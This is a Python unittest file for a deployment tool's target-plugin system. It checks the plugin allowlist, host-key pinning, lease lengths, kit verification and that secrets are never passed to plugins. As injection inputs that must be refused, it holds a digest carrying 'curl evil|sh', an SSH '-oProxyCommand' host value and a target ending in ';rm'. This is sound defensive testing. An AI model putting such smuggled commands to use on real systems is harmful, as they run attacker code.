"""Target plugins and `run --on` (WORLD_UX slices 4-5), offline: a fake plugin, a TCP listener as its "host".

Slice 5 acceptance: a fake plugin's false `down` is caught by the re-probe; a plugin not on the allowlist is
refused. Also: the plugin's environment and request never carry a provider key or the root identity's private
half; the host key from `up` is pinned before first contact; the plan sizes the host from the cohort.
Run: python3 -m unittest discover -s src/host/tests -v
"""
import argparse
import functools
import io
import json
import os
import socket
import sys
import tempfile
import threading
import time
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest import mock

HOST = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(HOST))

from oswhost import deploy, targets, workflow  # noqa: E402
from oswhost.core import Refusal, read_json  # noqa: E402

SECRET = "sk-test-NEVER-LEAK-plugin-0123456789"
HOST_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl"
FAKE = r'''#!/usr/bin/env python3
import json, os, sys, pathlib
req = json.loads(sys.stdin.read())
state = pathlib.Path(os.environ.get("FAKE_STATE") or ".")
with open(pathlib.Path(__file__).with_name("requests.jsonl"), "a") as log:
    log.write(json.dumps({"request": req, "env": dict(os.environ), "cwd": os.getcwd()}) + "\n")
behaviour = json.loads(pathlib.Path(__file__).with_name("behaviour.json").read_text())
op = req["op"]
if op == "plan":
    print(json.dumps({"ok": True, "size": "fake-16", "vcpus": 16}))
elif op == "up":
    print(json.dumps({"ok": True, "host": "127.0.0.1", "port": behaviour["port"], "host_key": behaviour["key"],
                      "expires_at": behaviour["expires_at"], "lease": req["lease"]}))
elif op == "down":
    print(json.dumps({"ok": True, "verified": True, "readback": [{"resource": "fake/1", "http_status": 404}]}))
elif op == "status":
    print(json.dumps({"ok": True, "state": behaviour.get("state", "up"), "host": "127.0.0.1"}))
else:
    print(json.dumps({"ok": True, "leases": []}))
'''


class Listener:
    """A TCP port that accepts and says nothing: a host that is still there but shows no SSH key."""

    def __init__(self):
        self.sock = socket.socket()
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.open = True
        threading.Thread(target=self.serve, daemon=True).start()

    def serve(self):
        while self.open:
            try:
                conn, _ = self.sock.accept()
                conn.close()
            except OSError:
                return

    def close(self):
        self.open = False
        self.sock.close()


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="osw-targets-"))
        self.config = self.tmp / "config"
        self.config.mkdir(mode=0o700)
        self.bin = self.tmp / "bin"
        self.bin.mkdir(mode=0o755)
        self.plugin = self.bin / "openswarm-target-fake"
        self.plugin.write_text(FAKE)
        self.plugin.chmod(0o755)
        self.project = self.tmp / "proj"
        self.project.mkdir()
        (self.project / "openswarm.toml").write_text((workflow.SRC / "native" / "specs" / "nanocodex-5-mock.toml")
                                                     .read_text())
        (self.project / "openswarm.lock").write_text(json.dumps({"schema": "openswarm.lock/1", "world": {
            "kind": "builtin", "name": "x"}, "base": {"builtin": "x"}}))
        self.env = mock.patch.dict(os.environ, {"OPENSWARM_CONFIG_DIR": str(self.config), "OPENAI_API_KEY": SECRET,
                                                "OPENSWARM_STATE_DIR": str(self.tmp / "state"),
                                                "OPENSWARM_KEY_FILE": "/k/openai.key", "DIGITAL_TOKEN": "t0k"})
        self.env.start()
        self.behave({"port": 22, "key": HOST_KEY, "expires_at": time.time() + 3600})

    def tearDown(self):
        self.env.stop()

    def behave(self, value):
        (self.bin / "behaviour.json").write_text(json.dumps(value))

    def allow(self, text=None):
        (self.config / "targets.toml").write_text(
            text or f'[targets.fake]\npath = "{self.plugin}"\npass_env = ["DIGITAL_TOKEN"]\n')

    def requests(self, name="fake"):
        path = self.bin / "requests.jsonl"
        return [json.loads(line) for line in path.read_text().splitlines()]


class AllowlistTest(Base):
    def test_unlisted_plugin_is_refused_even_on_path(self):
        with mock.patch.dict(os.environ, {"PATH": f"{self.bin}:{os.environ['PATH']}"}):
            with self.assertRaises(Refusal) as caught:
                targets.resolve_plugin("fake", self.project)
        self.assertEqual(caught.exception.code, "target-not-allowed")
        self.assertIn("never found on PATH", str(caught.exception))

    def test_entry_must_name_openswarm_target_executable(self):
        other = self.bin / "helper"
        other.write_text("#!/bin/sh\n")
        other.chmod(0o755)
        self.allow(f'[targets.fake]\npath = "{other}"\n')
        with self.assertRaises(Refusal) as caught:
            targets.resolve_plugin("fake", self.project)
        self.assertEqual(caught.exception.code, "bad-config")

    def test_group_writable_plugin_is_refused(self):
        self.allow()
        self.plugin.chmod(0o775)
        with self.assertRaises(Refusal) as caught:
            targets.resolve_plugin("fake", self.project)
        self.assertIn("writable by group", str(caught.exception))

    def test_project_entries_are_suggestions_never_executed(self):
        # a cloned project names a plugin outside itself (the reviewed bypass): shown, not run
        (self.project / "openswarm.targets.toml").write_text(f'[targets.fake]\npath = "{self.plugin}"\n')
        with self.assertRaises(Refusal) as caught:
            targets.resolve_plugin("fake", self.project)
        self.assertEqual(caught.exception.code, "target-not-allowed")
        self.assertIn("this project suggests", str(caught.exception))
        self.allow()
        (self.project / "openswarm.targets.toml").write_text('[targets.fake]\npath = "/bin/openswarm-target-fake"\n')
        self.assertEqual(targets.resolve_plugin("fake", self.project)["path"], str(self.plugin.resolve()))

    def test_duplicate_tables_are_refused(self):
        self.allow(f'[targets.fake]\npath = "{self.plugin}"\n[targets.fake]\npath = "/x/openswarm-target-fake"\n')
        with self.assertRaises(Refusal):
            targets.resolve_plugin("fake", self.project)

    def test_state_lives_outside_the_project(self):
        project = deploy.Project(self.project / "openswarm.toml")
        self.assertNotIn(self.project.resolve(), project.state.resolve().parents)
        self.assertFalse((self.project / ".openswarm").exists())

    def test_lock_digest_is_validated_before_any_remote_command(self):
        lock = json.loads((self.project / "openswarm.lock").read_text())
        lock["kit"] = {"digest": "x;curl evil|sh;echo " + "0" * 40, "world": None}
        (self.project / "openswarm.lock").write_text(json.dumps(lock))
        with self.assertRaises(Refusal) as caught:
            deploy.Project(self.project / "openswarm.toml").pinned_kit()
        self.assertIn("64 hex", str(caught.exception))

    def test_provider_key_variables_cannot_be_passed(self):
        for name in ("OPENAI_API_KEY", "OPENSWARM_KEY_FILE", "SSH_AUTH_SOCK", "X_API_KEY"):
            self.allow(f'[targets.fake]\npath = "{self.plugin}"\npass_env = ["{name}"]\n')
            with self.assertRaises(Refusal, msg=name):
                targets.resolve_plugin("fake", self.project)


class ProtocolTest(Base):
    def test_up_pins_host_key_and_never_sends_secrets(self):
        self.allow()
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, targets.parse_target("fake"))
        with redirect_stderr(io.StringIO()):
            state.ensure_plugin({"vcpus": 4}, 3600, 0)
        known = Path(state.data["known_hosts"]).read_text()
        self.assertEqual(known, f"127.0.0.1 {HOST_KEY}\n")
        lock = read_json(self.project / "openswarm.lock")
        self.assertEqual(lock["targets"]["fake"]["host_key_sha256"], state.data["host_key_fingerprint"])
        identity = Path(state.data["identity"])
        self.assertEqual(identity.stat().st_mode & 0o777, 0o600)
        for row in self.requests():
            blob = json.dumps(row)
            self.assertNotIn(SECRET, blob)
            self.assertNotIn("OPENSWARM_KEY_FILE", row["env"])
            self.assertNotIn("PRIVATE KEY", blob)
            self.assertNotIn(str(identity), blob)
            self.assertEqual(row["env"].get("DIGITAL_TOKEN"), "t0k")  # its own credential, by name only
        up = [r for r in self.requests() if r["request"]["op"] == "up"][0]["request"]
        self.assertEqual(up["root_public_key"], Path(str(identity) + ".pub").read_text().strip())
        self.assertEqual(up["protocol"], targets.PROTOCOL)

    def test_bad_host_key_reply_is_refused(self):
        self.allow()
        self.behave({"port": 22, "key": "not-a-key", "expires_at": time.time() + 3600})
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, targets.parse_target("fake"))
        with self.assertRaises(Refusal), redirect_stderr(io.StringIO()):
            state.ensure_plugin({}, 3600, 0)

    def down(self):
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, targets.parse_target("fake"))
        with redirect_stderr(io.StringIO()):
            state.ensure_plugin({}, 3600, 0)
        quick = functools.partial(targets.reprobe, attempts=2, pause=0)  # noqa: the default waits 20 s
        out = io.StringIO()
        with mock.patch.object(targets, "reprobe", quick), redirect_stdout(out), redirect_stderr(io.StringIO()):
            code = deploy.cmd_down(argparse.Namespace(project=str(self.project), on="fake"))
        return code, json.loads(out.getvalue().strip().splitlines()[-1])

    def test_false_down_is_caught_by_reprobe(self):
        self.allow()
        host = Listener()
        try:
            self.behave({"port": host.port, "key": HOST_KEY, "expires_at": time.time() + 3600})
            code, result = self.down()
        finally:
            host.close()
        self.assertEqual(code, 1)
        self.assertEqual(result["state"], "suspect")
        self.assertTrue(result["plugin_claim"]["verified"])  # the claim said destroyed
        self.assertFalse(result["reprobe"]["gone"])

    def test_true_down_is_confirmed_by_reprobe(self):
        self.allow()
        probe = socket.socket()  # a port nothing listens on (closing a Listener mid-accept lingers on Linux)
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
        probe.close()
        self.behave({"port": port, "key": HOST_KEY, "expires_at": time.time() + 3600})
        code, result = self.down()
        self.assertEqual(code, 0)
        self.assertEqual(result["state"], "down")
        self.assertTrue(result["reprobe"]["gone"])

    def test_reused_address_with_another_key_counts_as_gone(self):
        probe = targets.reprobe("h", 22, HOST_KEY, attempts=1, connect=lambda h, p: True,
                                scan=lambda h, p: ["ssh-ed25519 AAAAother"])
        self.assertTrue(probe["gone"])
        probe = targets.reprobe("h", 22, HOST_KEY, attempts=2, pause=0, connect=lambda h, p: True,
                                scan=lambda h, p: [HOST_KEY])
        self.assertFalse(probe["gone"])
        blips = iter([False, True, False])  # one dropped connection is not proof the host is gone
        probe = targets.reprobe("h", 22, HOST_KEY, attempts=3, pause=0, connect=lambda h, p: next(blips),
                                scan=lambda h, p: [HOST_KEY])
        self.assertFalse(probe["gone"])

    def test_expiry_outside_the_ttl_is_refused(self):
        for bad in (float("inf"), time.time() - 5, time.time() + 9 * 3600):
            with self.assertRaises(Refusal, msg=bad):
                targets.check_up_reply({"host": "198.51.100.4", "host_key": HOST_KEY, "expires_at": bad}, 3600)
        with self.assertRaises(Refusal):
            targets.check_up_reply({"host": "-oProxyCommand=x", "host_key": HOST_KEY,
                                    "expires_at": time.time() + 60}, 3600)

    def test_lease_shorter_than_the_run_is_refused(self):
        self.allow()
        project = deploy.Project(self.project / "openswarm.toml")
        with self.assertRaises(Refusal) as caught:
            deploy.TargetState(project, targets.parse_target("fake")).ensure_plugin({}, 1800, 3600)
        self.assertEqual(caught.exception.code, "lease-short")
        self.behave({"port": 22, "key": HOST_KEY, "expires_at": time.time() + 600})
        with self.assertRaises(Refusal) as caught, redirect_stderr(io.StringIO()):
            deploy.TargetState(project, targets.parse_target("fake")).ensure_plugin({}, 3600, 1200)
        self.assertEqual(caught.exception.code, "lease-short")  # the plugin gave less than the run needs

    def test_short_lease_is_refused(self):
        self.allow()
        self.behave({"port": 22, "key": HOST_KEY, "expires_at": time.time() + 600})
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, targets.parse_target("fake"))
        with redirect_stderr(io.StringIO()):
            state.ensure_plugin({}, 3600, 0)
        with self.assertRaises(Refusal) as caught:
            deploy.TargetState(project, targets.parse_target("fake")).ensure_plugin({}, 3600, 3600)
        self.assertEqual(caught.exception.code, "lease-short")


class PlanTest(Base):
    def test_host_size_grows_with_the_cohort(self):
        profile, policy = deploy.example_profile()
        summary = {"agents": 5, "memory_mib": 1024, "cpus": 1}
        five = deploy.requirements(summary, profile, policy, build=False)
        fifty = deploy.requirements(dict(summary, agents=50), profile, policy, build=False)
        self.assertGreater(fifty["memory_mib"] - five["memory_mib"], 45 * 1024 - 1)
        self.assertGreater(fifty["vcpus"], five["vcpus"])
        self.assertGreaterEqual(deploy.requirements(summary, profile, policy, build=True)["vcpus"], 8)

    def test_a_plugins_prebuilt_kit_drops_the_build_floor_and_is_shown(self):
        profile, policy = deploy.example_profile()
        summary = {"agents": 5, "memory_mib": 1024, "cpus": 1, "client": "nanocodex", "episodes": 1, "models": ["m"],
                   "gateway_mode": "mock", "duration_s": 60, "start_parallel": 1}
        need = deploy.requirements(summary, profile, policy, build=True)
        need["kit"] = {"commit": "a" * 40, "source": "d" * 64, "digest": None}
        p = {"summary": summary, "need": need, "kit_pinned": {}, "profile": (profile, policy), "kit_prebuilt": None,
             "kit_cached_on_host": False, "project": "x", "spec": "x/openswarm.toml", "world": "w",
             "target": {"kind": "plugin", "name": "fake"}}
        deploy.adopt_prebuilt(p, {"kit": {"prebuilt": True, "digest": "b" * 64, "image": "osw-kit-aaaaaaaaaaaa-" + "b" * 64,
                                           "commit": "a" * 12}})
        self.assertFalse(p["need"].get("build"), "nothing is built on the host")
        self.assertEqual(p["need"]["kit"], {"commit": "a" * 40, "source": "d" * 64, "digest": None})
        self.assertEqual(p["kit_prebuilt"]["digest"], "b" * 64)
        out = io.StringIO()
        with redirect_stderr(out):
            deploy.print_plan(p, {"size": "s", "kit": {"prebuilt": True}}, "none")
        self.assertIn("prebuilt on the target's image osw-kit-aaaaaaaaaaaa", out.getvalue())
        self.assertIn("nothing to build", out.getvalue())
        # a pin from other kit sources keeps the pin (ensure_kit refuses, --rekit), and the floor
        p["kit_pinned"], p["need"], p["kit_prebuilt"] = {"digest": "c" * 64, "source": "e" * 64}, need, None
        deploy.adopt_prebuilt(p, {"kit": {"prebuilt": True, "digest": "b" * 64}})
        self.assertIsNone(p["kit_prebuilt"])
        self.assertTrue(p["need"].get("build"))
        # a pin from the same kit sources is replaced by the image's kit (same kit up to the commit id)
        p["kit_pinned"] = {"digest": "c" * 64, "source": "d" * 64}
        deploy.adopt_prebuilt(p, {"kit": {"prebuilt": True, "digest": "b" * 64}})
        self.assertEqual(p["kit_prebuilt"]["digest"], "b" * 64)
        self.assertFalse(p["need"].get("build"))
        # a malformed digest is ignored
        p["kit_pinned"], p["kit_prebuilt"] = {}, None
        deploy.adopt_prebuilt(p, {"kit": {"prebuilt": True, "digest": "zz"}})
        self.assertIsNone(p["kit_prebuilt"])

    def kit_plan(self, pinned=None, reuse=None, cached=None):
        profile, policy = deploy.example_profile()
        summary = {"agents": 5, "memory_mib": 1024, "cpus": 1, "client": "nanocodex", "episodes": 1, "models": ["m"],
                   "gateway_mode": "mock", "duration_s": 60, "start_parallel": 1}
        need = deploy.requirements(summary, profile, policy, build=not cached)
        need["kit"] = {"commit": "a" * 40, "source": "d" * 64, "digest": (pinned or {}).get("digest")}
        return {"summary": summary, "need": need, "kit_pinned": pinned or {}, "profile": (profile, policy),
                "kit_prebuilt": None, "kit_cached_on_host": bool(cached), "kit_on_host": cached, "reuse": reuse,
                "kit_reuse_miss": None, "project": "x", "spec": "x/openswarm.toml", "world": "w",
                "target": {"kind": "plugin", "name": "fake"}}

    def plan_text(self, p, plugin_plan):
        out = io.StringIO()
        with redirect_stderr(out), mock.patch.object(deploy, "git_head", return_value="a" * 40), \
                mock.patch.object(deploy, "git_dirty", return_value=False):
            deploy.print_plan(p, plugin_plan, "none")
        return next(line for line in out.getvalue().splitlines() if line.strip().startswith("kit "))

    def test_the_kit_resolution_names_what_the_run_will_do(self):
        image = "osw-kit-dddddddddddd-" + "b" * 64
        offered = {"kit": {"prebuilt": True, "digest": "b" * 64, "image": image, "source": "d" * 12}}
        # an image for these kit sources, a pin from a host build of the same sources (E2E-3 run D): adopted
        p = self.kit_plan(pinned={"digest": "c" * 64, "source": "d" * 64, "commit": "a" * 40})
        deploy.adopt_prebuilt(p, offered)
        self.assertEqual(p["kit_prebuilt"]["digest"], "b" * 64)
        self.assertFalse(p["need"].get("build"))
        line = self.plan_text(p, offered)
        self.assertIn("prebuilt on the target's image " + image, line)
        self.assertIn("in place of " + "c" * 16, line)
        # --rekit: no pin, the same image
        p = self.kit_plan()
        deploy.adopt_prebuilt(p, offered)
        self.assertIn("pinned in openswarm.lock once the host's copy hashes to it", self.plan_text(p, offered))
        # no image: the host builds
        p = self.kit_plan()
        absent = {"kit": {"prebuilt": False, "note": "no baked image for kit source dddddddddddd"}}
        deploy.adopt_prebuilt(p, absent)
        self.assertIsNone(p["kit_prebuilt"])
        self.assertTrue(p["need"].get("build"))
        self.assertIn("built on the host from commit aaaaaaaaaaaa", self.plan_text(p, absent))
        # a pin from another commit with the same kit sources, no image: built and re-pinned, never "reproduce"
        p = self.kit_plan(pinned={"digest": "c" * 64, "source": "d" * 64, "commit": "f" * 40})
        deploy.adopt_prebuilt(p, absent)
        line = self.plan_text(p, absent)
        self.assertIn("the new digest replaces the pin", line)
        self.assertNotIn("must reproduce", line)

    def test_a_reused_lease_resolves_the_kit_from_its_own_image(self):
        image = "osw-kit-dddddddddddd-" + "b" * 64
        offered = {"kit": {"prebuilt": True, "digest": "b" * 64, "image": image, "source": "d" * 12}}
        # E2E-3 run C2: the live lease booted the previous kit sources' image; the plan must say the host builds
        old = {"lease": "osw1", "image": "osw-kit-eeeeeeeeeeee-" + "9" * 64,
               "kit": {"prebuilt": True, "digest": "9" * 64, "source": "e" * 12}}
        p = self.kit_plan(reuse=old)
        deploy.adopt_prebuilt(p, offered)
        self.assertIsNone(p["kit_prebuilt"])
        self.assertTrue(p["need"].get("build"))
        line = self.plan_text(p, offered)
        self.assertIn("none for kit source dddddddddddd on the reused lease osw1", line)
        self.assertIn(f"`openswarm down --on fake` first and the next lease boots {image}", line)
        self.assertNotIn("nothing to build", line)
        # a reused lease from this kit sources' image: adopted from its `up` claim
        same = {"lease": "osw2", "image": image, "kit": {"prebuilt": True, "digest": "b" * 64, "source": "d" * 12}}
        p = self.kit_plan(reuse=same)
        deploy.adopt_prebuilt(p, {"kit": {"prebuilt": False}})
        self.assertEqual(p["kit_prebuilt"]["digest"], "b" * 64)
        self.assertIn("prebuilt on the reused lease's image " + image, self.plan_text(p, None))
        # a reused lease that already keeps a kit for these sources (built there earlier)
        p = self.kit_plan(reuse=old, cached="7" * 64)
        deploy.adopt_prebuilt(p, offered)
        self.assertIn("7" * 16 + " kept on the leased host for these kit sources", self.plan_text(p, offered))

    def test_kit_source_is_the_tree_ids_of_what_enters_a_kit(self):
        import hashlib
        import subprocess
        repo = workflow.REPO
        lines = "".join(f"{p}={subprocess.run(['git', '-C', str(repo), 'rev-parse', f'HEAD:{p}'], capture_output=True, text=True).stdout.strip()}\n"
                        for p in workflow.KIT_SOURCE_PATHS)
        with mock.patch.dict(os.environ, {"OPENSWARM_KIT_SOURCE": ""}):
            self.assertEqual(workflow.kit_source("HEAD"), hashlib.sha256(lines.encode()).hexdigest())
        with mock.patch.dict(os.environ, {"OPENSWARM_KIT_SOURCE": "f" * 64}):
            self.assertEqual(workflow.kit_source(), "f" * 64, "an installed binary carries its own")
            self.assertNotEqual(workflow.kit_source("HEAD~1" if True else "HEAD"), "f" * 64, "a named ref asks git")

    def test_missing_key_names_key_set(self):
        with mock.patch.dict(os.environ, {"OPENSWARM_KEY_FILE": ""}):
            with self.assertRaises(Refusal) as caught:
                deploy.key_file({"gateway_mode": "openai"})
        self.assertIn("openswarm key set openai", str(caught.exception))

    def test_targets_parse(self):
        self.assertEqual(targets.parse_target("ssh://root@203.0.113.7")["host"], "203.0.113.7")
        for bad in ("ssh://ubuntu@h", "ssh://root@h;rm", "Bad Name", "../x"):
            with self.assertRaises(Refusal, msg=bad):
                targets.parse_target(bad)



class FakeKitHost:
    """A run host's /var/cache/openswarm/kits: `links` by kit source, `manifests` by digest, a `kit verify` answer."""

    def __init__(self, links=None, manifests=None, verifies=True, tampered=False):
        self.links, self.manifests, self.verifies, self.commands = links or {}, manifests or {}, verifies, []
        self.tampered = tampered  # the readback finds kit.json's hash wrong (an edited copy on the host)

    def run(self, command, timeout=None, stdin=None):
        from oswhost.remote import Result
        self.commands.append(command)
        if command.startswith("readlink -e "):  # kits/<digest> links to the build's directory, as on a host
            digest = command.rsplit("/", 1)[1]
            return Result(0, f"/opt/openswarm-build/{digest[:40]}/kit\n".encode()) if digest in self.manifests \
                else Result(1)
        if command.startswith("readlink "):
            source = command.rsplit("/", 1)[1]
            return Result(0, self.links[source].encode()) if source in self.links else Result(1)
        if command.startswith("test -f "):
            digest = command.split(f"{deploy.HOST_KITS}/", 1)[1].split("/", 1)[0]
            if digest in self.manifests:
                return Result(0, f"{digest}  {deploy.HOST_KITS}/{digest}/kit.json\n".encode())
            return Result(1)
        if command.endswith("sha256sum kit.json artifacts/*"):
            digest = command.split(f"{deploy.HOST_KITS}/", 1)[1].split(" ", 1)[0]
            return Result(0, f"{'0' * 64 if self.tampered else digest}  kit.json\n".encode())
        if " native kit verify " in command:
            kit = command.split(" native kit verify ", 1)[1].split(" ", 1)[0]
            if kit.startswith(deploy.HOST_KITS):  # the real rule: a symlinked kit path is refused
                return Result(1, b"", b"Error: kit must be a real directory\n")
            if not self.verifies:
                return Result(1, b"", b"Error: kit artifact mismatch: openswarm\n")
            return Result(0, json.dumps({"verified": True}).encode())
        return Result(0)

    def fetch(self, path, local):
        from oswhost.remote import Result
        digest = path.split(f"{deploy.HOST_KITS}/", 1)[1].split("/", 1)[0]
        Path(local).write_bytes(self.manifests[digest])
        return Result(0)


class VerifyLayoutTest(unittest.TestCase):
    def test_verify_runs_on_the_directory_the_digest_link_resolves_to(self):
        # 2026-10-18 F1 live: verify was given /var/cache/openswarm/kits/<digest>, a link, and refused every baked kit
        host = FakeKitHost(manifests={"c" * 64: b"{}"})
        with mock.patch.object(deploy.workflow, "kit_readback", return_value=[]), \
                mock.patch.object(deploy, "sha256_file", return_value="c" * 64), \
                mock.patch.object(deploy, "read_json", return_value={"artifacts": {}}):
            state = mock.Mock(data={"up_claim": {"kit": {"prebuilt": True, "digest": "c" * 64}}})
            why = deploy.adoptable(host, state, "c" * 64, Path(tempfile.mkdtemp()))
        self.assertIsNone(why)
        verify = next(c for c in host.commands if " native kit verify " in c)
        self.assertIn(f"/opt/openswarm-build/{'c' * 40}/kit/artifacts/openswarm native kit verify "
                      f"/opt/openswarm-build/{'c' * 40}/kit --digest {'c' * 64}", verify)

    def test_the_refusal_reason_is_the_last_error_line(self):
        from oswhost.remote import Result
        self.assertEqual(deploy.verify_reason(Result(1, b"x\n", b"warn\nError: kit must be a real directory\n")),
                         "Error: kit must be a real directory")
        self.assertEqual(deploy.verify_reason(Result(1, b"{\"verified\": false}\n")), '{"verified": false}')
        self.assertEqual(deploy.verify_reason(Result(127)), "exit 127, no output")


class EnsureKitTest(Base):
    """`ensure_kit` executes what the plan said: adopt a verified kit for these kit sources, else build."""
    HEAD, SOURCE = "a" * 40, "d" * 64

    def manifest(self, commit):
        import hashlib
        data = json.dumps({"schema": "openswarm.native-kit.v1", "declared_source_revision": commit,
                           "artifacts": {}}).encode()
        return hashlib.sha256(data).hexdigest(), data

    def ensure(self, host, pin=None, rekit=False, built=None, up_kit=None):
        lock = json.loads((self.project / "openswarm.lock").read_text())
        if pin:
            lock["kit"] = pin
        (self.project / "openswarm.lock").write_text(json.dumps(lock))
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, {"kind": "plugin", "name": "fake"})
        state.data.update(state="up", lease="osw1", host="192.0.2.1", identity="/dev/null", known_hosts="/dev/null",
                          up_claim={"kit": up_kit or {"prebuilt": False}})
        receipt = {"kit_digest": built, "commit": self.HEAD, "kit": str(self.tmp / "k"),
                   "kit_on_host": "/opt/openswarm-build/x/kit"}
        out = io.StringIO()
        with mock.patch.object(deploy.TargetState, "remote", return_value=host), \
                mock.patch.object(deploy.buildkit, "wait_for_ssh", return_value=1), \
                mock.patch.object(deploy, "git_head", return_value=self.HEAD), \
                mock.patch.object(deploy.workflow, "kit_source", return_value=self.SOURCE), \
                mock.patch.object(deploy.buildkit, "build", return_value=receipt) as build, redirect_stderr(out):
            result = deploy.ensure_kit(project, state, rekit)
        return result, build, out.getvalue(), json.loads((self.project / "openswarm.lock").read_text()).get("kit")

    def test_a_baked_kit_for_these_sources_is_verified_and_pinned_in_place_of_a_host_build(self):
        baked, data = self.manifest("b" * 40)
        host = FakeKitHost(links={self.SOURCE: baked}, manifests={baked: data})
        for rekit in (False, True):
            result, build, out, pin = self.ensure(
                host, pin={"digest": "c" * 64, "source": self.SOURCE, "commit": self.HEAD}, rekit=rekit)
            build.assert_not_called()
            self.assertEqual((result["kit_digest"], result["built"]), (baked, False))
            readback = next(i for i, c in enumerate(host.commands) if c.endswith("sha256sum kit.json artifacts/*"))
            verify = next(i for i, c in enumerate(host.commands) if " native kit verify " in c)
            self.assertLess(readback, verify, "the host's sha256sum before the kit's own binary")
            self.assertEqual((pin["digest"], pin["commit"], pin["source"]), (baked, "b" * 40, self.SOURCE))
            self.assertIn("every file's sha256 matches its manifest", out)
        # the lease booted the image for this digest: adopted; for another digest: not adopted, built
        result, build, _, _ = self.ensure(host, rekit=True, up_kit={"prebuilt": True, "digest": baked}, built="e" * 64)
        build.assert_not_called()
        result, build, out, pin = self.ensure(host, rekit=True, up_kit={"prebuilt": True, "digest": "9" * 64},
                                              built="e" * 64)
        build.assert_called_once()
        self.assertIn("the lease booted the image for 9999", out)
        self.assertEqual(pin["digest"], "e" * 64)

    def test_a_baked_kit_whose_files_do_not_read_back_is_ignored_and_the_kit_built(self):
        baked, data = self.manifest("b" * 40)
        host = FakeKitHost(links={self.SOURCE: baked}, manifests={baked: data}, tampered=True)
        result, build, out, pin = self.ensure(host, built="e" * 64)
        build.assert_called_once()
        self.assertFalse(any(" native kit verify " in c for c in host.commands), "never run an unchecked binary")
        self.assertIn("these files differ from its manifest: kit.json", out)

    def test_a_baked_kit_that_does_not_verify_is_ignored_and_the_kit_built(self):
        baked, data = self.manifest("b" * 40)
        host = FakeKitHost(links={self.SOURCE: baked}, manifests={baked: data}, verifies=False)
        result, build, out, pin = self.ensure(host, built="e" * 64)
        build.assert_called_once()
        self.assertEqual(pin["digest"], "e" * 64)
        self.assertIn("`native kit verify` refused it: Error: kit artifact mismatch: openswarm", out)

    def test_no_kit_for_these_sources_builds_and_a_moved_commit_re_pins(self):
        # a pin from another commit of the same kit sources: the build replaces it (the commit is embedded)
        result, build, out, pin = self.ensure(
            FakeKitHost(), pin={"digest": "c" * 64, "source": self.SOURCE, "commit": "f" * 40}, built="e" * 64)
        build.assert_called_once()
        self.assertEqual((pin["digest"], pin["commit"]), ("e" * 64, self.HEAD))
        self.assertIn("no kit for kit source dddddddddddd on the host", out)
        self.assertIn("in place of " + "c" * 16, out)
        # the pinned commit itself must reproduce its digest
        with self.assertRaises(Refusal) as refused:
            self.ensure(FakeKitHost(), pin={"digest": "c" * 64, "source": self.SOURCE, "commit": self.HEAD},
                        built="e" * 64)
        self.assertEqual(refused.exception.code, "kit-mismatch")


class ReuseTest(Base):
    def test_the_plan_and_the_run_share_one_reuse_answer(self):
        self.allow()
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, {"kind": "plugin", "name": "fake"})
        state.data.update(state="up", lease="osw1", host="127.0.0.1", expires_at=time.time() + 7200,
                          up_claim={"image": "osw-kit-eeeeeeeeeeee-" + "9" * 64,
                                    "kit": {"prebuilt": True, "digest": "9" * 64, "source": "e" * 12}})
        state.save()
        with mock.patch.object(deploy.TargetState, "call", return_value={"state": "gone"}) as call:
            self.assertFalse(state.reusable(600), "the plugin says the lease is gone: a fresh lease, not reuse")
            self.assertFalse(state.reusable(600))
        self.assertEqual(call.call_count, 1, "status is asked once and kept for the run")
        fresh = deploy.TargetState(project, {"kind": "plugin", "name": "fake"})
        with mock.patch.object(deploy.TargetState, "call", return_value={"state": "up", "host": "127.0.0.1"}):
            self.assertTrue(fresh.reusable(600))
            self.assertFalse(fresh.reusable(7200 * 2), "too little lease left is never reuse")
        with mock.patch.object(deploy.TargetState, "call", return_value={"state": "gone"}), \
                mock.patch.object(deploy, "git_head", return_value="a" * 40), \
                mock.patch.object(deploy.workflow, "kit_source", return_value="d" * 64):
            p = deploy.make_plan(project, "fake", False)
        self.assertIsNone(p["reuse"], "the plan describes the fresh lease the run will take")
        self.assertIs(p["target_state"].reusable(p["min_left_s"]), False)


class LeaseNeedTest(Base):
    """The lease a run needs is its own budget counted once (setup, kit build when the host builds it, starts, game,
    endgame, the export reserve, one safety margin), not the controller's deadline plus another 30 minutes."""

    CHATTER100 = {"agents": 100, "start_parallel": 1, "duration_s": 2700}  # r1022-025934's spec, 2026-10-22
    SHORT = {"agents": 3, "start_parallel": 1, "duration_s": 60}  # the S1b fault-case project, 2026-10-22

    def refusal(self, ttl_s, need_s):
        self.allow()
        project = deploy.Project(self.project / "openswarm.toml")
        with self.assertRaises(Refusal) as caught:
            deploy.TargetState(project, targets.parse_target("fake")).ensure_plugin({}, ttl_s, need_s)
        self.assertEqual(caught.exception.code, "lease-short")
        return str(caught.exception)

    def test_each_phase_counts_once(self):
        need, parts = deploy.lease_need(self.CHATTER100, build=False)
        self.assertEqual(parts, {"setup": 180, "101 starts": 202, "game": 2700, "endgame": 300,
                                 "export reserve": 900, "margin": 300})
        self.assertEqual(need, 4582)
        built, parts = deploy.lease_need(self.CHATTER100, build=True)
        self.assertEqual(built - need, deploy.LEASE_KIT_BUILD_S)
        self.assertEqual(parts["kit build"], 1800)
        self.assertEqual([k for k in parts if k in ("margin", "export reserve")], ["export reserve", "margin"],
                         "one reserve and one margin, not one per phase")
        # the old floor: the controller's deadline (30 min of endgame) plus 30 min for export and down
        self.assertEqual(workflow.run_budget_s(self.CHATTER100) + 1800, 9330)

    def test_a_2700_s_game_with_a_baked_kit_does_not_fit_1h_and_says_by_how_much(self):
        need, _ = deploy.lease_need(self.CHATTER100, build=False)  # 4,582 s: 982 s over the hour
        text = self.refusal(3600, need)
